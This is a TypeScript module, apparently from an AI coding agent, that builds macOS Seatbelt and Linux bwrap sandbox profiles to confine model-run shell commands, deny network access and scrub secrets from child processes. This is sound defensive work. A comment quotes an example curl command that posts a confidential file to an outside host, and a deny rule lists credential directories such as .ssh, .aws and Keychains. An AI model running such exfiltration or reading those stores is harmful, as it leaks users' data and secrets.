import { execFileSync } from 'child_process';
import path from 'node:path';
import { accessSync, mkdtempSync, rmSync, closeSync, constants, fstatSync, openSync, readSync, realpathSync } from 'node:fs';
import { isSovereign } from '../security/sovereign';
import { isOfflineInspection, scopedInspection } from '../tools/shell.readonly';

// Sandbox commands see the workspace, runtime dependencies and private scratch.
// Thread, offline and autonomous policies retain their separate network rules.

let enabled = false;
export function setSandboxEnabled(v: boolean): void { enabled = v; }

/**
 * Is the sandbox active for this call?
 *
 * Sovereign mode forces it on and cannot be toggled off, because the in-process egress perimeter
 * (`security/egress.perimeter.ts`) governs THIS process and a subprocess has its own network stack.
 * `curl -X POST https://elsewhere -d @confidential.pdf` is invisible to the perimeter, so the only
 * thing standing between the model and that command is the kernel's network namespace. A sovereign
 * claim with the sandbox switched off is not a sovereign claim.
 */
export function isSandboxEnabled(): boolean {
  return enabled || isSovereign() || Boolean(process.env.BIMAX_THREAD_ROOT) || process.env.BIMAX_ISOLATED_PROJECT === '1';
}

let availableCache: boolean | null = null;
/** The usable OS sandbox backend for this platform, or null. Cached after the first real probe. */
export function sandboxBackend(): 'seatbelt' | 'bwrap' | null {
  if (availableCache === false) return null;
  const bin = process.platform === 'darwin' ? 'sandbox-exec'
    : process.platform === 'linux' ? 'bwrap'
    : null;
  if (!bin) { availableCache = false; return null; }
  if (availableCache === true) return bin === 'sandbox-exec' ? 'seatbelt' : 'bwrap';
  try {
    // Merely finding the executable is insufficient: Ubuntu 24.04 can install bwrap while
    // AppArmor forbids the user namespace it needs. Probe the same kernel primitive commands use.
    const probeArgs = bin === 'sandbox-exec'
      ? ['-p', '(version 1) (allow default)', '/usr/bin/true']
      : ['--ro-bind', '/', '/', '--dev', '/dev', '--proc', '/proc', '--die-with-parent', '/bin/true'];
    execFileSync(bin, probeArgs, { stdio: 'ignore', timeout: 5_000 });
    availableCache = true;
    return bin === 'sandbox-exec' ? 'seatbelt' : 'bwrap';
  } catch {
    availableCache = false;
    return null;
  }
}

/** The executable that runs a sandboxed command on this platform, or null when none is available. */
export function sandboxBin(): string | null {
  const b = sandboxBackend();
  return b === 'seatbelt' ? 'sandbox-exec' : b === 'bwrap' ? 'bwrap' : null;
}

/** True when an OS sandbox backend (seatbelt on macOS, bwrap on Linux) is available. */
export function sandboxAvailable(): boolean {
  return sandboxBackend() !== null;
}

// Bind only system toolchains and the selected workspace. Mount temporary storage
// before the workspace so that projects inside /tmp are still visible.
export function buildBwrapArgv(writableRoot: string, denyNetwork: boolean): string[] {
  const args = ['--die-with-parent', '--unshare-pid', '--dev', '/dev', '--proc', '/proc', '--tmpfs', '/tmp'];
  for (const dir of ['/usr', '/bin', '/sbin', '/lib', '/lib64', '/etc/alternatives', '/etc/ssl/certs',
    '/etc/ld.so.cache', '/etc/resolv.conf', '/etc/hosts', '/etc/nsswitch.conf', '/etc/passwd', '/etc/group',
    '/opt/hostedtoolcache/node']) {
    args.push('--ro-bind-try', dir, dir);
  }
  args.push('--bind', writableRoot, writableRoot, '--remount-ro', '/', '--chdir', writableRoot);
  if (denyNetwork) args.push('--unshare-net');
  return [...args, '/bin/sh', '-c'];
}

// Allow the system runtime and toolchain, never the entire home, /tmp or
// /private/var/folders. Metadata is needed to traverse parent directories.
// Seatbelt evaluates the resolved target, including for links from the project.
function seatbeltPath(dir: string) {
  // macOS aliases these two roots. Do not follow project-controlled symlinks.
  return JSON.stringify(dir.replace(/^\/(tmp|var)(?=\/|$)/, '/private/$1'));
}

type CheckIPC = { dir: string; preload: string };
function privateSocketRules(scratch: string, ipc?: CheckIPC): string[] {
  if (!ipc || isSovereign() || floorRoot() || path.dirname(ipc.dir) !== scratch ||
      !/^ipc-[a-zA-Z0-9]{6}$/.test(path.basename(ipc.dir)) ||
      !/^\/private\/tmp\/bimax-ipc-[a-zA-Z0-9]{6}\/local\.cjs$/.test(ipc.preload)) return [];
  return [
    '(allow file-read-data (literal ' + JSON.stringify(ipc.preload) + '))',
    '(allow network-bind network-outbound (subpath ' + JSON.stringify(ipc.dir) + '))',
  ];
}

function readPolicy(roots: string[]): string[] {
  const system = [
    '/System/Library', '/System/Volumes/Preboot/Cryptexes/OS', '/dev/fd', '/bin', '/sbin', '/usr/bin', '/usr/sbin', '/usr/lib', '/usr/libexec', '/usr/share',
    '/Library/Developer', '/Applications/Xcode.app', '/private/var/db/timezone',
    '/opt/homebrew/Cellar', '/opt/homebrew/lib/node_modules', '/usr/local/Cellar',
    '/usr/local/bin', '/usr/local/lib/node_modules', '/private/etc/ssl/certs',
  ];
  // setup-node and version managers install Node outside the system directories.
  // Only include the binary and its own runtime files, never arbitrary PATH roots.
  const node = process.execPath;
  if (/\/(?:hostedtoolcache\/node|\.nvm\/versions\/node)\/v?\d+\.\d+\.\d+(?:\/(?:arm64|x64))?\/bin\/node$/.test(node)) {
    system.push(path.dirname(path.dirname(node)));
  }
  // dyld opens / itself at launch. Grant the literal directory only.
  const files = ['/', '/dev/null', '/dev/urandom', '/dev/random', '/dev/tty', '/dev/stdin',
    '/dev/stdout', '/dev/stderr', '/private/etc/hosts', '/private/etc/resolv.conf',
    '/opt/homebrew/etc/openssl@3/openssl.cnf', '/usr/local/etc/openssl@3/openssl.cnf', '/private/etc/protocols', '/private/etc/services', '/private/etc/localtime', '/private/etc/ssl/cert.pem'];
  return [
    '(deny file-read-data)',
    '(allow file-read-data',
    ...[...roots, ...system].map(dir => '  (subpath ' + seatbeltPath(dir) + ')'),
    ...files.map(file => '  (literal ' + JSON.stringify(file) + ')'),
    ')',
    // Protect credential directories even when a user selects a parent folder.
    '(deny file-read-data (regex #"/([.]ssh|[.]aws|[.]gnupg|[.]kube|Library/Keychains|[.]npmrc|[.]netrc|[.]git-credentials)(/|$)"))',
  ];
}

// Ordinary and autonomous commands get a private temp directory for their
// lifetime. Isolated and disposable checks already have dedicated scratch.
export function commandScratch(offline = false) {
  if (offline || process.platform !== 'darwin' || (!floorRoot() && (!isSandboxEnabled() || process.env.BIMAX_ISOLATED_PROJECT === '1'))) return undefined;
  const dir = mkdtempSync('/private/tmp/bimax-shell-');
  return {
    dir, env: { TMPDIR: dir, TMP: dir, TEMP: dir, npm_config_cache: path.join(dir, 'npm-cache') },
    dispose() { try { rmSync(dir, { recursive: true, force: true }); } catch { /* private scratch only */ } },
  };
}

function workspaceProfile(root: string, offline: boolean, temp?: string): string {
  const roots = temp ? [root, temp] : [root];
  return [
    '(version 1)', '(allow default)',
    ...readPolicy(roots),
    ...(offline ? ['(deny network*)'] : []),
    '(deny file-write*)',
    '(allow file-write*',
    ...roots.map(dir => '  (subpath ' + seatbeltPath(dir) + ')'),
    '  (literal "/dev/null") (literal "/dev/stdout") (literal "/dev/stderr") (literal "/dev/tty"))',
  ].join('\n');
}

export function buildProfile(cwd: string): string { return workspaceProfile(cwd, false); }
export function buildOfflineProfile(cwd: string): string { return workspaceProfile(cwd, true); }

// A CLI review may only read the disposable source snapshot and write
// its own synthetic fixtures. No shell, inherited Node flags or IPC grants.
export function reviewCommandArgv(project: string, fixtures: string, entry: string, args: string[]): string[] {
  if (!process.env.BIMAX_THREAD_ROOT || floorRoot() || sandboxBackend() !== 'seatbelt' ||
      !/^\/private\/tmp\/bimax-check-[a-zA-Z0-9]{6}\/project$/.test(project) ||
      path.dirname(fixtures) !== path.dirname(project) || !/^probe-[a-zA-Z0-9]{6}$/.test(path.basename(fixtures)) ||
      !path.resolve(entry).startsWith(project + path.sep) || realpathSync(entry) !== entry ||
      realpathSync(fixtures) !== fixtures) throw new Error('No isolated command review is available.');
  const profile = [
    '(version 1)', '(allow default)', '(deny network*)', '(deny file-write*)', '(deny appleevent-send)',
    ...readPolicy([project, fixtures]),
    '(allow file-write* (literal "/dev/null") (subpath ' + seatbeltPath(fixtures) + '))',
  ].join('\n');
  return ['/usr/bin/sandbox-exec', '-p', profile, '/usr/bin/env', 'node', '--', entry, ...args];
}

// /usr/bin/git can be a developer-tools launcher rather than a usable Git.
// Pin Git alone, without adding package-manager directories to reader PATH.
function inspectionGit(): string {
  for (const dir of (process.env.PATH ?? '').split(path.delimiter)) {
    if (dir !== '/opt/homebrew/bin' && dir !== '/usr/local/bin') continue;
    try {
      accessSync(dir + '/git', constants.X_OK);
      return dir + '/git';
    } catch { /* Try the next installed location. */ }
  }
  return '/usr/bin/git';
}

/** Routine checks get no project write access and no network. Only the engine's
 * fresh coverage and disposable check directories may be writable. Never fall back to a bare shell. */
export function offlineCheckArgv(command: string, coverage?: string, scratch?: string, ipc?: CheckIPC): string[] {
  if (!process.env.BIMAX_THREAD_ROOT || floorRoot() || sandboxBackend() !== 'seatbelt')
    throw new Error('The read-only check sandbox is unavailable.');
  const profile = [
    '(version 1)', '(allow default)', '(deny network*)', '(deny file-write*)',
    ...readPolicy([scratch ?? process.env.BIMAX_THREAD_ROOT, ...(coverage ? [coverage] : [])]),
    '(deny appleevent-send)',
    '(allow file-write* (literal "/dev/null"))',
    ...(scratch ? privateSocketRules(path.join(scratch, 'scratch'), ipc) : []),
    ...(scratch ? ['(allow file-write* (subpath ' + seatbeltPath(scratch) + '))'] : []),
    ...(coverage ? [`(allow file-write* (subpath ${seatbeltPath(coverage)}))`] : []),
  ].join('\n');
  // Static readers, including children launched by find and xargs, must
  // never resolve a namesake from the repository or a user PATH entry.
  const scoped = scopedInspection(command);
  if (command.startsWith('cd ') && !scoped) throw new Error('The inspection folder changed before launch.');
  const readers = 'export PATH=/usr/bin:/bin\n' + (command.includes('git ') ?
    'export GIT_OPTIONAL_LOCKS=0 GIT_ALLOW_PROTOCOL= GIT_TERMINAL_PROMPT=0\n' +
    'git() { ' + inspectionGit() + ' --no-pager -c core.fsmonitor=false -c core.hooksPath=/dev/null "$@"; }\n' : '');
  const script = scoped
    ? readers + "cd -P '" + scoped.dir + "' && [ \"$PWD\" = '" + scoped.dir + "' ] || exit 1\n" + scoped.body
    : isOfflineInspection(command) ? readers + command : command;
  return ['-p', profile, '/bin/sh', '-c', script];
}

function isolatedProjectProfile(cwd: string, ipc?: CheckIPC): string {
  const scratch = path.join(path.dirname(cwd), 'scratch');
  return [
    '(version 1)',
    '(allow default)',
    '(deny network*)',
    '(deny file-write*)',
    ...readPolicy([cwd, scratch]),
    ...privateSocketRules(scratch, ipc),
    `(allow file-write* (subpath ${seatbeltPath(cwd)}) (subpath ${seatbeltPath(scratch)})`,
    '  (literal "/dev/null") (literal "/dev/stdout") (literal "/dev/stderr") (literal "/dev/tty"))',
  ].join('\n');
}

// Apple's diff copies pipes to hard-coded /tmp/diff.* files, ignoring TMPDIR.
// Materialize only process-substitution operands inside our private scratch
// instead. The original command still goes through approval and Seatbelt.
function seatbeltScript(command: string, temp?: string): string {
  if (!process.env.BIMAX_THREAD_ROOT || !temp || !command.includes('<(') || !/\bdiff\s/.test(command)) return command;
  return [
    // macOS Bash 3 releases process substitution descriptors after the
    // first child. Pass all operands to one child, never as shell source.
    "diff() { /bin/bash --noprofile --norc -c '",
    '  i=0; declare -a operands',
    '  d=$(/usr/bin/mktemp -d "$TMPDIR/diff.XXXXXXXX") || exit 2',
    '  for arg in "$@"; do',
    '    if [[ "$arg" =~ ^/dev/fd/[0-9]+$ ]]; then',
    '      /bin/cat "$arg" > "$d/$i" || exit 2',
    '      arg="$d/$i"',
    '    fi',
    '    operands[i++]="$arg"',
    '  done',
    '  /usr/bin/diff "${operands[@]}"',
    "' diff \"$@\"; }",
    command,
  ].join('\n');
}

/**
 * If sandboxing is enabled and available, return the argv (excluding the binary — use sandboxBin())
 * to run `command` sandboxed via execFile, so no shell-quoting hazard. Returns null when sandboxing
 * does not apply, signalling the caller to run the command normally.
 */
export function sandboxArgv(command: string, cwd: string, ipc?: CheckIPC, temp?: string): string[] | null {
  if (!isSandboxEnabled()) return null;
  const backend = sandboxBackend();
  if (!backend && enabled) throw new Error('Shell sandboxing is enabled but no OS backend is available.');
  if (process.env.BIMAX_THREAD_ROOT) {
    if (!backend) throw new Error('This thread requires an OS sandbox for shell commands; none is available.');
    cwd = process.env.BIMAX_THREAD_ROOT;
  }
  // Sovereign mode denies the network at the kernel. The ordinary profile deliberately permits it —
  // an npm install or a git fetch is normal work — but under sovereign mode that permission is the
  // one hole the in-process perimeter cannot see through.
  const denyNetwork = isSovereign();
  // Process substitution requires Bash. Select it only after approval, inside
  // the same Seatbelt profile and with the thread's filtered environment.
  const shell = process.env.BIMAX_THREAD_ROOT && /[<>]\(|\$\{PIPESTATUS\[/.test(command)
    ? ['/bin/bash', '--noprofile', '--norc', '-c'] : ['/bin/sh', '-c'];
  if (process.env.BIMAX_ISOLATED_PROJECT === '1') {
    if (backend !== 'seatbelt') throw new Error('The isolated project requires the macOS shell sandbox.');
    return ['-p', isolatedProjectProfile(cwd, ipc), ...shell, seatbeltScript(command, path.join(path.dirname(cwd), 'scratch'))];
  }
  if (backend === 'seatbelt') {
    return ['-p', workspaceProfile(cwd, denyNetwork, temp), ...shell, seatbeltScript(command, temp)];
  }
  if (backend === 'bwrap') return [...buildBwrapArgv(cwd, denyNetwork), command];
  return null;
}

/**
 * Why the sovereign shell must refuse rather than degrade.
 *
 * Where no OS sandbox backend exists (Windows, or a macOS box without `sandbox-exec`), the ordinary
 * path runs the command unsandboxed with a warning. Under sovereign mode that is the wrong trade:
 * an unenforced shell is exactly the unproven assumption the mode exists to remove, and a warning
 * an operator may not read is not a control. Returns the refusal text, or null when the shell may run.
 */
export function sovereignShellBlockedReason(): string | null {
  if (!isSovereign()) return null;
  if (sandboxAvailable()) return null;
  return 'Sovereign mode is on, but this platform has no OS sandbox backend (need sandbox-exec on ' +
    'macOS or bwrap on Linux), so a shell command cannot be denied the network at the kernel. ' +
    'A subprocess is outside the in-process egress perimeter, so BashTool is disabled rather than ' +
    'run with unproven isolation. Turn sovereign mode off to run shell commands on this machine.';
}

// ---------------------------------------------------------------------------
// Sandbox FLOOR (BiMax v2) — mandatory isolation for autonomous episodes.
//
// Dream/self-play workers run model-chosen commands with nobody watching, so they get a
// floor that no toggle can lower: file writes confined to the episode worktree, network
// denied at the kernel, and a scrubbed child env (no API keys reachable from Bash).
// The floor is carried in the worker thread's own env copy (Worker({ env })), so it
// scopes to the episode without touching the parent session's settings.
// ---------------------------------------------------------------------------

export const FLOOR_ENV = 'BIMAX_SANDBOX_FLOOR';

/** The floor root for THIS thread (set for dream/autonomous workers), or null. */
export function floorRoot(): string | null {
  const v = process.env[FLOOR_ENV];
  return v && v.trim() ? v : null;
}

export function buildFloorProfile(root: string, temp?: string): string {
  return workspaceProfile(root, true, temp);
}

// Child processes of a floored episode never see the parent env (API keys, tokens):
// only what a build/test toolchain needs to function.
const FLOOR_ENV_ALLOWLIST = ['PATH', 'HOME', 'SHELL', 'TMPDIR', 'LANG', 'LC_ALL', 'TERM', 'USER', 'LOGNAME'];

// Finder can put a different Node ahead of Homebrew. Only prefer a matching
// installation already on PATH. Never evaluate or source a project version file.
function projectNodePath(root: string, search: string): string {
  try {
    const file = path.join(root, '.nvmrc');
    const fd = openSync(file, constants.O_RDONLY | constants.O_NOFOLLOW | constants.O_NONBLOCK);
    let value: string;
    try {
      if (!fstatSync(fd).isFile()) return search;
      const bytes = Buffer.alloc(65);
      const length = readSync(fd, bytes);
      if (length > 64) return search;
      value = bytes.toString('utf8', 0, length).trim();
    } finally { closeSync(fd); }
    const pin = /^v?(\d+(?:\.\d+){0,2})$/.exec(value)?.[1];
    if (!pin) return search;
    const dirs = search.split(path.delimiter);
    for (const dir of dirs) {
      if (dir !== '/opt/homebrew/bin' && dir !== '/usr/local/bin') continue;
      const prefix = path.dirname(dir);
      let binary: string;
      try { binary = realpathSync(path.join(dir, 'node')); } catch { continue; }
      const version = /^node(?:@\d+)?\/(\d+\.\d+\.\d+)(?:_\d+)?\/bin\/node$/
        .exec(path.relative(path.join(prefix, 'Cellar'), binary))?.[1];
      if (version === pin || version?.startsWith(pin + '.')) {
        // Only the versioned Node bin, never an entire reordered Homebrew PATH.
        return path.dirname(binary) + path.delimiter + search;
      }
    }
  } catch { /* Missing or unusable pin: keep the inherited toolchain. */ }
  return search;
}

// Expo metadata and Wrangler logs otherwise target the user’s real home.
// Use only locations already writable by the existing macOS sandbox.
export function checkCache(command: string, offline?: boolean, scratch?: string) {
  const root = process.env.BIMAX_THREAD_ROOT;
  if (!root || process.platform !== 'darwin' || floorRoot() || !/\b(?:npm|npx|pnpm|yarn|expo)\b/.test(command)) return undefined;
  if (offline && !scratch) return undefined;
  const isolated = process.env.BIMAX_ISOLATED_PROJECT === '1';
  const base = scratch ?? (isolated ? path.join(path.dirname(root), 'scratch') : '/private/tmp');
  const dir = mkdtempSync(path.join(base, 'expo-'));
  return {
    env: { __UNSAFE_EXPO_HOME_DIRECTORY: dir, WRANGLER_LOG_PATH: path.join(dir, 'logs'),
      XDG_CONFIG_HOME: path.join(dir, 'config'), ...((offline || isolated || isSovereign()) && { EXPO_OFFLINE: '1' }) },
    dispose() {
      try { rmSync(dir, { recursive: true, force: true }); } catch { /* best effort */ }
    },
  };
}

export function floorChildEnv(): NodeJS.ProcessEnv {
  // Do not ask toolchains to open denied personal config files or run user hooks.
  const out: NodeJS.ProcessEnv = {
    GIT_CONFIG_NOSYSTEM: '1', GIT_CONFIG_GLOBAL: '/dev/null', npm_config_userconfig: '/dev/null',
  };
  for (const k of FLOOR_ENV_ALLOWLIST) {
    if (process.env[k] !== undefined) out[k] = process.env[k];
  }
  if (process.platform === 'darwin' && process.env.BIMAX_THREAD_ROOT && out.PATH)
    out.PATH = projectNodePath(process.env.BIMAX_THREAD_ROOT, out.PATH);
  if (process.env.BIMAX_ISOLATED_PROJECT === '1' && process.env.BIMAX_THREAD_ROOT) {
    out.TMPDIR = path.join(path.dirname(process.env.BIMAX_THREAD_ROOT), 'scratch');
    // The sandbox already denies network access. Fail fast instead of waiting
    // for registry retries, and keep npm's cache writes inside the checkout owner.
    out.npm_config_offline = 'true';
    out.npm_config_cache = path.join(out.TMPDIR, 'npm-cache');
  } else if (floorRoot() && sandboxAvailable()) {
    // Autonomous workers also run without network. Let npm report missing
    // packages directly instead of exhausting a command timeout on retries.
    out.npm_config_offline = 'true';
  }
  return out;
}

/**
 * When this thread has a floor but the OS can't enforce it (non-macOS or sandbox-exec
 * missing), autonomous Bash must NOT silently run with ambient authority — return the
 * reason to block it. `BIMAX_SANDBOX_FLOOR_SOFT=1` is the explicit opt-out (runs
 * unsandboxed but still with the scrubbed child env).
 */
export function floorBlockedReason(): string | null {
  if (!floorRoot()) return null;
  if (sandboxAvailable()) return null;
  if (process.env.BIMAX_SANDBOX_FLOOR_SOFT === '1') return null;
  return 'this is a sandboxed autonomous episode, but no OS sandbox backend is available on this ' +
    'platform (need sandbox-exec on macOS or bwrap on Linux). Bash is disabled for the episode; ' +
    'set BIMAX_SANDBOX_FLOOR_SOFT=1 to explicitly allow unsandboxed autonomous commands.';
}

/**
 * Argv (excluding the binary — use sandboxBin()) to run `command` under the floor profile, or null
 * when no floor applies (or it is soft-bypassed / unenforceable — callers must consult
 * floorBlockedReason() first). The floor ignores the user-level `enabled` toggle: episodes cannot
 * lower it, and it denies network (seatbelt `deny network*` / bwrap `--unshare-net`).
 */
export function floorArgv(command: string, temp?: string): string[] | null {
  if (process.env.BIMAX_ISOLATED_PROJECT === '1') return null;
  const root = floorRoot();
  if (!root) return null;
  const backend = sandboxBackend();
  if (backend === 'seatbelt') return ['-p', buildFloorProfile(root, temp), '/bin/sh', '-c', command];
  if (backend === 'bwrap') return [...buildBwrapArgv(root, true), command];
  return null;
}

/** Test seam: override/reset the cached sandbox-exec availability probe. */
export function _setSandboxAvailableForTests(v: boolean | null): void {
  availableCache = v;
}
